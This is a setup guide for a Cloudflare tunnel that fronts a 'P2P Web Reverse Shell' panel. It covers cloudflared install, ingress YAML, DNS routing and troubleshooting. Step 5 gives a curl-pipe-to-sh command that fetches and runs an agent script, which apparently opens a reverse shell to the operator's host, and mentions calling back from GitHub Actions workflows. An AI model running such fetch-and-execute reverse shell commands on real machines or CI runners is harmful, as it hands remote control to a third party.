# Cloudflared tunnel setup (Cloud Shell)

> 中文版本：[cloudflared.zh-CN.md](cloudflared.zh-CN.md)

This doc covers only the Cloudflare tunnel that “Cloud Shell / P2P Web Reverse Shell” depends on. **No keys or certificate contents are included.** Tunnel credentials stay in the environment where you run cloudflared; this app never reads or stores them.

## What you need

| Requirement | Notes |
| --- | --- |
| A Cloudflare account with your domain onboarded | Only Cloudflare-managed domains can use Tunnel |
| One **named tunnel** | Quick tunnels (trycloudflare) get random hostnames and are not stable — testing only |
| Two subdomains | One TCP (shells), one HTTP (agent script) |
| Somewhere to run cloudflared | Host, separate container or system service — must reach this app's ports |

Defaults used here (all configurable in the panel):

- `rsh.51pwn.com` → shell reverse connections (TCP)
- `r18.51pwn.com` → one-command agent script (HTTP, served on every path)

## Download / install

- Releases (Linux amd64/arm64, macOS, Windows): <https://github.com/cloudflare/cloudflared/releases>
- macOS: `brew install cloudflared`
- Debian/Ubuntu: use the `.deb` from releases, or the single-file binary for your arch
- Docker: reuse an existing cloudflared container; just point its ingress at this app

## 1. Create a named tunnel

```bash
cloudflared tunnel login          # browser auth, writes cert.pem (never commit it)
cloudflared tunnel create rcm     # any name; note the tunnel ID
```

You get a tunnel ID and a credentials JSON path used by `config.yml`.

## 2. Configure ingress (both hostnames)

In the `config.yml` used by cloudflared, **before** the `http_status:404` catch-all:

```yaml
tunnel: <tunnel-id>
credentials-file: /path/to/<tunnel-id>.json

ingress:
  # shell reverse connections (TCP)
  - hostname: rsh.51pwn.com
    service: tcp://host.docker.internal:4433

  # one-command agent script (HTTP)
  - hostname: r18.51pwn.com
    service: http://host.docker.internal:8088
    originRequest:
      httpHostHeader: r18.51pwn.com

  # required catch-all
  - service: http_status:404
```

**Which origin address to use** (important):

| Where cloudflared runs | Shell origin | Script origin |
| --- | --- | --- |
| Same host as this app (bare metal) | `tcp://127.0.0.1:4433` | `http://127.0.0.1:8088` |
| Separate container / another host | `tcp://host.docker.internal:4433` | `http://host.docker.internal:8088` |

- Inside a container `127.0.0.1` is the **container itself**, not this app — use `host.docker.internal` (on Linux hosts add `extra_hosts: host.docker.internal:host-gateway`; Docker Desktop provides it).
- Ports must match this app: shells default to `4433`, web/script to `8088`.

## 3. DNS (both hostnames)

```bash
cloudflared tunnel route dns rcm rsh.51pwn.com
cloudflared tunnel route dns rcm r18.51pwn.com
```

Equivalent to adding a **proxied (orange-cloud) CNAME** to `<tunnel-id>.cfargotunnel.com` for each. Ingress without DNS records will not resolve.

## 4. Run and self-test

```bash
cloudflared tunnel run rcm        # or keep it running via docker / systemd
```

Restart cloudflared after every `config.yml` change.

Self-test:

```bash
# shell channel: map the tunnel to a loopback port
cloudflared access tcp --hostname rsh.51pwn.com --url 127.0.0.1:4433
# in another terminal
nc 127.0.0.1 4433

# script channel: should return the shell script
curl -fsSL https://r18.51pwn.com | head -3
```

`rsh.51pwn.com` is a **TCP** ingress — opening it in a browser or using plain `nc` against the hostname will not work; you must go through `cloudflared access` (the agent script does this automatically).

## 5. Optional: Cloudflare Access

With an Access service token on the hostname, callbacks need credentials:

- Agent script: `curl -fsSL https://r18.51pwn.com | CF_ACCESS_CLIENT_ID=<id> CF_ACCESS_CLIENT_SECRET=<secret> sh`
- GitHub Actions workflow: set `CF_ACCESS_CLIENT_ID` and `CF_ACCESS_CLIENT_SECRET` as repository secrets

## Troubleshooting

| Symptom | Cause / fix |
| --- | --- |
| Opening `rsh.51pwn.com` in a browser fails | Expected — it is a TCP ingress, use `cloudflared access` |
| `r18.51pwn.com` returns 526/502 | DNS not pointing at the tunnel, or ingress missing / cloudflared not restarted |
| Reverse shell never connects | Origin mistakenly set to `127.0.0.1` in a container (use `host.docker.internal`), or this app is not listening on 4433 |
| Config changes ignored | `config.yml` edits require a cloudflared restart |

For a throwaway test you can also use a quick tunnel:

```bash
cloudflared tunnel --url tcp://127.0.0.1:4433
```

Put the printed random hostname back into the panel; quick tunnels are not stable, use a named tunnel for real work.
